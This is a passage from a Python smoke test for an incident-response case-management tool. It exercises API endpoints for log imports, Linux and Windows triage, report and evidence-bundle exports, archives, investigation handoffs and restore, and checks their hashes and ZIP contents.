            f"{BASE_URL}/api/agent/runs?case_id={args.case_id}&limit=20",
        )
        agent_history_db_mtime_after = agent_history_db_path.stat().st_mtime_ns
        agent_run_history = json.loads(agent_run_history_body.decode("utf-8"))
        request_pack_pre_graph_status, _, request_pack_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        request_pack_pre_tasks_status, _, request_pack_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        request_pack_pre_commands_status, _, request_pack_pre_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        request_pack_status, _, request_pack_body = request(
            "POST", f"{BASE_URL}/api/cases/{args.case_id}/reports/request-pack"
        )
        request_pack_post_graph_status, _, request_pack_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        request_pack_post_tasks_status, _, request_pack_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        request_pack_post_commands_status, _, request_pack_post_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        request_pack_payload_probe = json.loads(request_pack_body.decode("utf-8"))
        request_pack_items_probe = (
            request_pack_payload_probe.get("pack", {}).get("items", [])
        )
        first_request_item_probe = (
            request_pack_items_probe[0] if request_pack_items_probe else {}
        )
        target_task_id_probe = (
            first_request_item_probe.get("task_id")
            or first_request_item_probe.get("source_ref")
            or ""
        )
        reply_import_status, _, reply_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/paste",
            {
                "case_id": args.case_id,
                "text": "客户回复：已补充 NAT Trace 所需日志导出方式和候选主机确认材料。",
                "source_type": "customer_supplement",
                "filename": "customer-reply-smoke.txt",
            },
        )
        reply_import_probe = json.loads(reply_import_body.decode("utf-8"))
        reply_evidence_id_probe = reply_import_probe.get("evidence_id", "")
        blocker_pre_tasks_status, _, blocker_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        blocker_pre_graph_status, _, blocker_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        blocker_pre_commands_status, _, blocker_pre_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        blocker_link_status, _, blocker_link_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/blocker-recovery/link",
            {
                "evidence_id": reply_evidence_id_probe,
                "task_id": target_task_id_probe,
                "request_pack_rel_path": request_pack_payload_probe.get(
                    "json_rel_path", ""
                ),
                "request_item_id": first_request_item_probe.get("item_id", ""),
                "request_item_source_ref": first_request_item_probe.get(
                    "source_ref", ""
                ),
                "operator_note": "portable smoke explicit blocker recovery link",
            },
        )
        blocker_post_link_tasks_status, _, blocker_post_link_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        blocker_post_link_graph_status, _, blocker_post_link_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        blocker_post_link_commands_status, _, blocker_post_link_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        blocker_resume_status, _, blocker_resume_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/tasks/{target_task_id_probe}/transition",
            {
                "to_status": "ready",
                "note": "portable smoke customer reply linked",
                "new_evidence_id": reply_evidence_id_probe,
            },
        )
        blocker_status_after_resume_status, _, blocker_status_after_resume_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/status"
        )
        web_log_import_status, _, web_log_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/paste",
            {
                "case_id": args.case_id,
                "text": build_web_log_smoke_text(),
                "source_type": "web_log",
                "filename": "web-access-smoke.log",
            },
        )
        auth_log_import_status, _, auth_log_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/paste",
            {
                "case_id": args.case_id,
                "text": build_auth_log_smoke_text(),
                "source_type": "auth_log",
                "filename": "auth-smoke.log",
            },
        )
        web_log_analysis_pre_graph_status, _, web_log_analysis_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        web_log_analysis_pre_tasks_status, _, web_log_analysis_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        web_log_analysis_pre_commands_status, _, web_log_analysis_pre_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        web_log_analysis_preview_status, _, web_log_analysis_preview_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/web-log-analysis",
            {"commit": False, "assume_year": 2026},
        )
        web_log_analysis_commit_status, _, web_log_analysis_commit_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/web-log-analysis",
            {"commit": True, "assume_year": 2026},
        )
        web_event_timeline_status, _, web_event_timeline_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{args.case_id}/timeline?source_types=web_event",
        )
        web_log_analysis_post_graph_status, _, web_log_analysis_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        web_log_analysis_post_tasks_status, _, web_log_analysis_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        web_log_analysis_post_commands_status, _, web_log_analysis_post_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        linux_process_import_status, _, linux_process_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/paste",
            {
                "case_id": args.case_id,
                "text": build_linux_process_smoke_text(),
                "source_type": "linux_processes",
                "filename": "linux-ps-aux-smoke.txt",
            },
        )
        linux_network_import_status, _, linux_network_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/paste",
            {
                "case_id": args.case_id,
                "text": build_linux_network_smoke_text(),
                "source_type": "linux_network",
                "filename": "linux-ss-smoke.txt",
            },
        )
        linux_cron_import_status, _, linux_cron_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/paste",
            {
                "case_id": args.case_id,
                "text": build_linux_cron_smoke_text(),
                "source_type": "linux_cron",
                "filename": "linux-cron-smoke.txt",
            },
        )
        linux_systemd_import_status, _, linux_systemd_import_body = request(
            "POST",
            f"{BASE_URL}/api/imports/paste",
            {
                "case_id": args.case_id,
                "text": build_linux_systemd_smoke_text(),
                "source_type": "linux_systemd",
                "filename": "linux-systemd-smoke.txt",
            },
        )
        linux_triage_pre_graph_status, _, linux_triage_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        linux_triage_pre_tasks_status, _, linux_triage_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        linux_triage_pre_commands_status, _, linux_triage_pre_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        linux_triage_preview_status, _, linux_triage_preview_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/linux-triage-analysis",
            {"commit": False, "assume_year": 2026},
        )
        linux_triage_commit_status, _, linux_triage_commit_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/linux-triage-analysis",
            {"commit": True, "assume_year": 2026},
        )
        linux_event_timeline_status, _, linux_event_timeline_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{args.case_id}/timeline?source_types=linux_event",
        )
        linux_triage_post_graph_status, _, linux_triage_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        linux_triage_post_tasks_status, _, linux_triage_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        linux_triage_post_commands_status, _, linux_triage_post_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        quick_triage_status, _, quick_triage_body = request(
            "POST",
            f"{BASE_URL}/api/playbooks/windows-quick-triage/run",
            {
                "case_id": args.case_id,
                "target_host": "WIN-FIN-023",
            },
        )
        triage_correlation_status, _, triage_correlation_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/triage-correlation",
            {"commit": True},
        )
        triage_correlation_graph_status, _, triage_correlation_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        triage_correlation_repeat_status, _, triage_correlation_repeat_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/triage-correlation",
            {"commit": True},
        )
        triage_correlation = json.loads(triage_correlation_body.decode("utf-8"))
        traceability_edge_id = next(
            (
                edge_id
                for edge_id in triage_correlation.get("created_edge_ids", [])
                if edge_id.startswith("EDGE-CORR-")
            ),
            "",
        )
        if traceability_edge_id:
            traceability_status, _, traceability_body = request(
                "GET",
                f"{BASE_URL}/api/cases/{args.case_id}/traceability/edges/{traceability_edge_id}",
            )
            traceability_repeat_status, _, traceability_repeat_body = request(
                "GET",
                f"{BASE_URL}/api/cases/{args.case_id}/traceability/edges/{traceability_edge_id}",
            )
        else:
            traceability_status = 0
            traceability_repeat_status = 0
            traceability_body = b"{}"
            traceability_repeat_body = b"{}"
        timeline_status, _, timeline_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/timeline"
        )
        timeline_repeat_status, _, timeline_repeat_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/timeline"
        )
        final_draft_status, _, final_draft_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/reports/final-draft",
        )
        final_draft_brief_status, _, final_draft_brief_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/reports/final-draft?variant=brief",
        )
        final_draft_docx_status, _, final_draft_docx_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/reports/final-draft/docx",
        )
        final_draft_docx_brief_status, _, final_draft_docx_brief_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/reports/final-draft/docx?variant=brief",
        )
        final_draft_pdf_status, _, final_draft_pdf_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/reports/final-draft/pdf",
        )
        final_draft_pdf_brief_status, _, final_draft_pdf_brief_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/reports/final-draft/pdf?variant=brief",
        )
        audit_export_status, _, audit_export_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/exports/audit-log",
        )
        evidence_bundle_pre_graph_status, _, evidence_bundle_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        evidence_bundle_pre_tasks_status, _, evidence_bundle_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        evidence_bundle_pre_commands_status, _, evidence_bundle_pre_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        evidence_bundle_status, _, evidence_bundle_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/exports/bundle",
        )
        evidence_bundle_post_graph_status, _, evidence_bundle_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        evidence_bundle_post_tasks_status, _, evidence_bundle_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        evidence_bundle_post_commands_status, _, evidence_bundle_post_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        evidence_bundle_history_pre_evidence_status, _, evidence_bundle_history_pre_evidence_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/evidence"
        )
        evidence_bundle_history_pre_audit_status, _, evidence_bundle_history_pre_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        quoted_case_id = urllib.parse.quote(args.case_id, safe="")
        evidence_bundle_history_status, _, evidence_bundle_history_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{quoted_case_id}/exports/bundles",
        )
        evidence_bundle_history_probe = json.loads(
            evidence_bundle_history_body.decode("utf-8")
        )
        evidence_bundle_history_items = evidence_bundle_history_probe.get(
            "bundles", []
        )
        evidence_bundle_history_first = (
            evidence_bundle_history_items[0] if evidence_bundle_history_items else {}
        )
        evidence_bundle_history_bundle_id = str(
            evidence_bundle_history_first.get("bundle_id", "")
        )
        if evidence_bundle_history_bundle_id:
            quoted_bundle_id = urllib.parse.quote(
                evidence_bundle_history_bundle_id,
                safe="",
            )
            (
                evidence_bundle_history_manifest_json_download_status,
                _,
                evidence_bundle_history_manifest_json_body,
            ) = request(
                "GET",
                f"{BASE_URL}/api/cases/{quoted_case_id}/exports/bundles/{quoted_bundle_id}/download?artifact=manifest_json",
            )
            (
                evidence_bundle_history_manifest_md_download_status,
                _,
                evidence_bundle_history_manifest_md_body,
            ) = request(
                "GET",
                f"{BASE_URL}/api/cases/{quoted_case_id}/exports/bundles/{quoted_bundle_id}/download?artifact=manifest_md",
            )
            (
                evidence_bundle_history_zip_download_status,
                _,
                evidence_bundle_history_zip_body,
            ) = request(
                "GET",
                f"{BASE_URL}/api/cases/{quoted_case_id}/exports/bundles/{quoted_bundle_id}/download?artifact=zip",
            )
        else:
            evidence_bundle_history_manifest_json_download_status = 0
            evidence_bundle_history_manifest_json_body = b"{}"
            evidence_bundle_history_manifest_md_download_status = 0
            evidence_bundle_history_manifest_md_body = b""
            evidence_bundle_history_zip_download_status = 0
            evidence_bundle_history_zip_body = b""
        evidence_bundle_history_post_graph_status, _, evidence_bundle_history_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        evidence_bundle_history_post_tasks_status, _, evidence_bundle_history_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        evidence_bundle_history_post_commands_status, _, evidence_bundle_history_post_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        evidence_bundle_history_post_evidence_status, _, evidence_bundle_history_post_evidence_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/evidence"
        )
        evidence_bundle_history_post_audit_status, _, evidence_bundle_history_post_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        case_archive_export_status, _, case_archive_export_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/archive",
        )
        case_archive_probe = json.loads(case_archive_export_body.decode("utf-8"))
        case_archive_zip_probe = home / str(case_archive_probe.get("zip_rel_path", ""))
        case_archive_conflict_status, _, _ = upload_zip_file(
            f"{BASE_URL}/api/case-archives/restore",
            case_archive_zip_probe,
            allow_http_error=True,
        )
        case_archive_post_graph_status, _, case_archive_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        case_archive_post_tasks_status, _, case_archive_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        case_archive_post_commands_status, _, case_archive_post_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        case_archive_list_status, _, case_archive_list_body = request(
            "GET", f"{BASE_URL}/api/cases/{quoted_case_id}/archives"
        )
        case_archive_list_probe = json.loads(case_archive_list_body.decode("utf-8"))
        case_archive_list_archives = case_archive_list_probe.get("archives", [])
        case_archive_list_first = (
            case_archive_list_archives[0] if case_archive_list_archives else {}
        )
        case_archive_list_archive_id = str(
            case_archive_list_first.get("archive_id", "")
        )
        if case_archive_list_archive_id:
            quoted_archive_id = urllib.parse.quote(case_archive_list_archive_id, safe="")
            (
                case_archive_list_manifest_json_download_status,
                _,
                case_archive_list_manifest_json_body,
            ) = request(
                "GET",
                f"{BASE_URL}/api/cases/{quoted_case_id}/archives/{quoted_archive_id}/download?artifact=manifest_json",
            )
            (
                case_archive_list_manifest_md_download_status,
                _,
                case_archive_list_manifest_md_body,
            ) = request(
                "GET",
                f"{BASE_URL}/api/cases/{quoted_case_id}/archives/{quoted_archive_id}/download?artifact=manifest_md",
            )
            (
                case_archive_list_zip_download_status,
                _,
                case_archive_list_zip_body,
            ) = request(
                "GET",
                f"{BASE_URL}/api/cases/{quoted_case_id}/archives/{quoted_archive_id}/download?artifact=zip",
            )
        else:
            case_archive_list_manifest_json_download_status = 0
            case_archive_list_manifest_json_body = b"{}"
            case_archive_list_manifest_md_download_status = 0
            case_archive_list_manifest_md_body = b""
            case_archive_list_zip_download_status = 0
            case_archive_list_zip_body = b""
        case_archive_list_post_graph_status, _, case_archive_list_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        case_archive_list_post_tasks_status, _, case_archive_list_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        (
            case_archive_list_post_commands_status,
            _,
            case_archive_list_post_commands_body,
        ) = request("GET", f"{BASE_URL}/api/cases/{args.case_id}/commands")
        (
            investigation_handoff_source_evidence_status,
            _,
            investigation_handoff_source_evidence_body,
        ) = request("GET", f"{BASE_URL}/api/cases/{args.case_id}/evidence")
        (
            investigation_handoff_source_commands_status,
            _,
            investigation_handoff_source_commands_body,
        ) = request("GET", f"{BASE_URL}/api/cases/{args.case_id}/commands")
        investigation_handoff_source_evidence = json.loads(
            investigation_handoff_source_evidence_body.decode("utf-8")
        ).get("evidence", [])
        investigation_handoff_source_commands = json.loads(
            investigation_handoff_source_commands_body.decode("utf-8")
        ).get("commands", [])
        investigation_handoff_source_evidence_item = next(
            (
                item
                for item in investigation_handoff_source_evidence
                if Path(str(item.get("stored_abs_path") or "")).is_file()
            ),
            {},
        )
        investigation_handoff_source_command_item = next(
            (
                item
                for item in investigation_handoff_source_commands
                if Path(str(item.get("stdout_abs_path") or "")).is_file()
                and Path(str(item.get("stderr_abs_path") or "")).is_file()
            ),
            {},
        )
        investigation_handoff_source_evidence_bytes = (
            Path(
                str(
                    investigation_handoff_source_evidence_item.get(
                        "stored_abs_path"
                    )
                    or ""
                )
            ).read_bytes()
            if investigation_handoff_source_evidence_item
            else b""
        )
        investigation_handoff_source_stdout_bytes = (
            Path(
                str(
                    investigation_handoff_source_command_item.get(
                        "stdout_abs_path"
                    )
                    or ""
                )
            ).read_bytes()
            if investigation_handoff_source_command_item
            else b""
        )
        investigation_handoff_source_stderr_bytes = (
            Path(
                str(
                    investigation_handoff_source_command_item.get(
                        "stderr_abs_path"
                    )
                    or ""
                )
            ).read_bytes()
            if investigation_handoff_source_command_item
            else b""
        )
        (
            investigation_handoff_export_status,
            _,
            investigation_handoff_export_body,
        ) = request(
            "POST",
            f"{BASE_URL}/api/cases/{quoted_case_id}/handoffs",
        )
        investigation_handoff_probe = json.loads(
            investigation_handoff_export_body.decode("utf-8")
        )
        investigation_handoff_zip_probe = home / str(
            investigation_handoff_probe.get("zip_rel_path", "")
        )
        investigation_handoff_archive_id = str(
            investigation_handoff_probe.get("case_archive", {}).get(
                "archive_id",
                "",
            )
        )
        investigation_handoff_archive_cleanup = {
            "archive_dir_rel_path": (
                "exports/case-archives/"
                f"{args.case_id}/{investigation_handoff_archive_id}"
            )
        }
        (
            investigation_handoff_same_home_conflict_status,
            _,
            investigation_handoff_same_home_conflict_body,
        ) = upload_zip_file(
            f"{BASE_URL}/api/investigation-handoffs/restore",
            investigation_handoff_zip_probe,
            allow_http_error=True,
        )
        (
            investigation_handoff_history_status,
            _,
            investigation_handoff_history_body,
        ) = request(
            "GET",
            f"{BASE_URL}/api/cases/{quoted_case_id}/handoffs?limit=20",
        )
        investigation_handoff_history = json.loads(
            investigation_handoff_history_body.decode("utf-8")
        )
        dossier_status, _, dossier_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{quoted_case_id}/dossier",
        )
        dossier = json.loads(dossier_body.decode("utf-8"))
        investigation_handoff_history_item = next(
            (
                item
                for item in investigation_handoff_history.get("handoffs", [])
                if item.get("handoff_id")
                == investigation_handoff_probe.get("handoff_id")
            ),
            {},
        )
        investigation_handoff_id = str(
            investigation_handoff_probe.get("handoff_id", "")
        )
        if investigation_handoff_id:
            quoted_handoff_id = urllib.parse.quote(
                investigation_handoff_id,
                safe="",
            )
            (
                investigation_handoff_download_status,
                _,
                investigation_handoff_download_body,
            ) = request(
                "GET",
                (
                    f"{BASE_URL}/api/cases/{quoted_case_id}/handoffs/"
                    f"{quoted_handoff_id}/download?artifact=zip"
                ),
            )
        else:
            investigation_handoff_download_status = 0
            investigation_handoff_download_body = b""
        investigation_handoff_fixed_seven_members = False
        investigation_handoff_component_hashes_valid = False
        investigation_handoff_contains_complete_case_archive = False
        investigation_handoff_download_sha256_matches_export = False
        # ``status=ready`` is the fixed-artifact structural status.  The
        # additive continuation readiness may legitimately be
        # ``review_required`` for this synthetic case (open blockers / no
        # verified Claim); that is still downloadable and must not fail the
        # portable artifact Gate.
        investigation_handoff_history_ready = (
            investigation_handoff_history_status == 200
            and investigation_handoff_history.get("schema_version")
            == "traceusb.investigation_handoff.list.v2"
            and investigation_handoff_history_item.get("status") == "ready"
            and investigation_handoff_history_item.get("warnings") == []
            and investigation_handoff_history_item.get("zip_sha256")
            == investigation_handoff_probe.get("zip_sha256")
        )
        investigation_handoff_continuation_readiness_review_required = (
            investigation_handoff_history_ready
            and isinstance(
                investigation_handoff_history_item.get("continuation_readiness"),
                dict,
            )
            and investigation_handoff_history_item["continuation_readiness"].get(
                "schema_version"
            )
            == "traceusb.investigation_handoff.readiness.v1"
            and investigation_handoff_history_item["continuation_readiness"].get(
                "status"
            )
            in {"ready", "review_required"}
            and investigation_handoff_history_item["continuation_readiness"].get(
                "confirmed_fact"
            )
            is False
        )
        investigation_handoff_schema_v1 = (
            investigation_handoff_probe.get("schema_version")
            == "traceusb.investigation_handoff.v1"
            and investigation_handoff_probe.get("case_id") == args.case_id
            and investigation_handoff_probe.get("component_count") == 6
            and len(
                str(investigation_handoff_probe.get("zip_sha256") or "")
            )
            == 64
        )
        investigation_handoff_export_audit_present = (
            investigation_handoff_probe.get("audit", {}).get("action_type")
            == "investigation.handoff.exported"
            and bool(
                investigation_handoff_probe.get("audit", {}).get("audit_id")
            )
        )
        investigation_handoff_history_path_bounded = (
            str(
                investigation_handoff_history_item.get(
                    "handoff_dir_rel_path"
                )
                or ""
            ).startswith(
                f"exports/investigation-handoffs/{args.case_id}/"
            )
            and str(
                investigation_handoff_history_item.get("zip_rel_path") or ""
            ).startswith(
                f"exports/investigation-handoffs/{args.case_id}/"
            )
        )
        investigation_handoff_no_llm_or_command_execution = (
            investigation_handoff_probe.get("side_effects", {}).get(
                "calls_llm"
            )
            is False
            and investigation_handoff_probe.get("side_effects", {}).get(
                "executes_commands"
            )
            is False
        )
        if investigation_handoff_download_status == 200:
            investigation_handoff_download_sha256_matches_export = (
                hashlib.sha256(
                    investigation_handoff_download_body
                ).hexdigest()
                == investigation_handoff_probe.get("zip_sha256")
            )
            with zipfile.ZipFile(
                io.BytesIO(investigation_handoff_download_body)
            ) as investigation_handoff_outer:
                investigation_handoff_outer_names = set(
                    investigation_handoff_outer.namelist()
                )
                investigation_handoff_outer_manifest = json.loads(
                    investigation_handoff_outer.read(
                        "manifest.json"
                    ).decode("utf-8")
                )
                investigation_handoff_components = (
                    investigation_handoff_outer_manifest.get(
                        "components",
                        [],
                    )
                )
                investigation_handoff_component_checks = []
                for component in investigation_handoff_components:
                    component_path = str(
                        component.get("bundle_rel_path") or ""
                    )
                    component_bytes = (
                        investigation_handoff_outer.read(component_path)
                        if component_path
                        in investigation_handoff_outer_names
                        else b""
                    )
                    investigation_handoff_component_checks.append(
                        bool(component_path)
                        and len(component_bytes)
                        == int(component.get("size", -1))
                        and hashlib.sha256(component_bytes).hexdigest()
                        == component.get("sha256")
                    )
                investigation_handoff_fixed_seven_members = (
                    len(investigation_handoff_outer.infolist()) == 7
                    and investigation_handoff_outer_names
                    == INVESTIGATION_HANDOFF_EXPECTED_MEMBERS
                )
                investigation_handoff_component_hashes_valid = (
                    len(investigation_handoff_components) == 6
                    and len(
                        {
                            str(item.get("component_id") or "")
                            for item in investigation_handoff_components
                        }
                    )
                    == 6
                    and all(investigation_handoff_component_checks)
                )
                investigation_handoff_nested_bytes = (
                    investigation_handoff_outer.read(
                        "traceusb/case-archive.zip"
                    )
                )
            with zipfile.ZipFile(
                io.BytesIO(investigation_handoff_nested_bytes)
            ) as investigation_handoff_nested:
                investigation_handoff_nested_names = set(
                    investigation_handoff_nested.namelist()
                )
                investigation_handoff_nested_manifest = json.loads(
                    investigation_handoff_nested.read(
                        "manifest.json"
                    ).decode("utf-8")
                )
                investigation_handoff_contains_complete_case_archive = (
                    investigation_handoff_nested_manifest.get("case_id")
                    == args.case_id
                    and investigation_handoff_nested_manifest.get(
                        "archive_id"
                    )
                    == investigation_handoff_archive_id
                    and f"case/{args.case_id}/case.db"
                    in investigation_handoff_nested_names
                    and any(
                        name.startswith(
                            f"case/{args.case_id}/evidence/raw/"
                        )
                        for name in investigation_handoff_nested_names
                    )
                    and any(
                        name.startswith(
                            f"case/{args.case_id}/evidence/commands/"
                        )
                        for name in investigation_handoff_nested_names
                    )
                )
        restore_port = select_available_loopback_port(HOST, int(PORT) + 1)
        restore_home = home.parent / f"trusb-r-{uuid.uuid4().hex[:8]}"
        restore_process: subprocess.Popen | None = None
        investigation_handoff_restore_status = 0
        investigation_handoff_restore_body = b"{}"
        investigation_handoff_restored_case_status = 0
        investigation_handoff_restored_evidence_status = 0
        investigation_handoff_restored_commands_status = 0
        investigation_handoff_restored_audit_status = 0
        investigation_handoff_restored_evidence_bytes_exact = False
        investigation_handoff_restored_command_output_exact = False
        investigation_handoff_restored_paths_rewritten = False
        investigation_handoff_restored_audit_authority_valid = False
        investigation_handoff_restore_case_removed_before_archive = False
        case_restore_status = 0
        case_restore_body = b"{}"
        restored_case_read_status = 0
        restored_case_read_body = b"{}"
        restored_evidence_read_status = 0
        restored_evidence_read_body = b'{"evidence":[]}'
        restored_commands_read_status = 0
        restored_commands_read_body = b'{"commands":[]}'
        restored_audit_read_status = 0
        restored_audit_read_body = b'{"audit_events":[]}'
        case_restore_paths_recomputed = False
        case_restore_evidence_chain_intact = False
        case_restore_command_outputs_readable = False
        case_restore_audit_present = False
        try:
            if restore_home.exists():
                shutil.rmtree(restore_home)
            shutil.copytree(
                home,
                restore_home,
                ignore=shutil.ignore_patterns("cases"),
            )
            (restore_home / "cases").mkdir(parents=True, exist_ok=True)
            restore_python = detect_runtime_python(restore_home) or runtime_python
            restore_process = launch_backend_for_home(
                home=restore_home,
                python_exe=restore_python,
                port=restore_port,
            )
            restore_base_url = f"http://{HOST}:{restore_port}"
            (
                investigation_handoff_restore_status,
                _,
                investigation_handoff_restore_body,
            ) = upload_zip_file(
                f"{restore_base_url}/api/investigation-handoffs/restore",
                investigation_handoff_zip_probe,
            )
            investigation_handoff_restore = json.loads(
                investigation_handoff_restore_body.decode("utf-8")
            )
            (
                investigation_handoff_restored_case_status,
                _,
                investigation_handoff_restored_case_body,
            ) = request(
                "GET",
                f"{restore_base_url}/api/cases/{args.case_id}",
            )
            (
                investigation_handoff_restored_evidence_status,
                _,
                investigation_handoff_restored_evidence_body,
            ) = request(
                "GET",
                f"{restore_base_url}/api/cases/{args.case_id}/evidence",
            )
            (
                investigation_handoff_restored_commands_status,
                _,
                investigation_handoff_restored_commands_body,
            ) = request(
                "GET",
                f"{restore_base_url}/api/cases/{args.case_id}/commands",
            )
            (
                investigation_handoff_restored_audit_status,
                _,
                investigation_handoff_restored_audit_body,
            ) = request(
                "GET",
                f"{restore_base_url}/api/cases/{args.case_id}/audit",
            )
            investigation_handoff_restored_case = json.loads(
                investigation_handoff_restored_case_body.decode("utf-8")
            )
            investigation_handoff_restored_evidence = json.loads(
                investigation_handoff_restored_evidence_body.decode("utf-8")
            ).get("evidence", [])
            investigation_handoff_restored_commands = json.loads(
                investigation_handoff_restored_commands_body.decode("utf-8")
            ).get("commands", [])
            investigation_handoff_restored_audits = json.loads(
                investigation_handoff_restored_audit_body.decode("utf-8")
            ).get("audit_events", [])
            investigation_handoff_restored_evidence_item = next(
                (
                    item
                    for item in investigation_handoff_restored_evidence
                    if item.get("evidence_id")
                    == investigation_handoff_source_evidence_item.get(
                        "evidence_id"
                    )
                ),
                {},
            )
            investigation_handoff_restored_command_item = next(
                (
                    item
                    for item in investigation_handoff_restored_commands
                    if item.get("command_id")
                    == investigation_handoff_source_command_item.get(
                        "command_id"
                    )
                ),
                {},
            )
            investigation_handoff_restored_evidence_path = Path(
                str(
                    investigation_handoff_restored_evidence_item.get(
                        "stored_abs_path"
                    )
                    or ""
                )
            )
            investigation_handoff_restored_stdout_path = Path(
                str(
                    investigation_handoff_restored_command_item.get(
                        "stdout_abs_path"
                    )
                    or ""
                )
            )
            investigation_handoff_restored_stderr_path = Path(
                str(
                    investigation_handoff_restored_command_item.get(
                        "stderr_abs_path"
                    )
                    or ""
                )
            )
            investigation_handoff_restored_evidence_bytes_exact = (
                investigation_handoff_restored_evidence_status == 200
                and bool(investigation_handoff_source_evidence_item)
                and investigation_handoff_restored_evidence_path.is_file()
                and investigation_handoff_restored_evidence_path.read_bytes()
                == investigation_handoff_source_evidence_bytes
                and investigation_handoff_restored_evidence_item.get("sha256")
                == investigation_handoff_source_evidence_item.get("sha256")
            )
            investigation_handoff_restored_command_output_exact = (
                investigation_handoff_restored_commands_status == 200
                and bool(investigation_handoff_source_command_item)
                and investigation_handoff_restored_stdout_path.is_file()
                and investigation_handoff_restored_stderr_path.is_file()
                and investigation_handoff_restored_stdout_path.read_bytes()
                == investigation_handoff_source_stdout_bytes
                and investigation_handoff_restored_stderr_path.read_bytes()
                == investigation_handoff_source_stderr_bytes
                and investigation_handoff_restored_command_item.get(
                    "output_sha256"
                )
                == investigation_handoff_source_command_item.get(
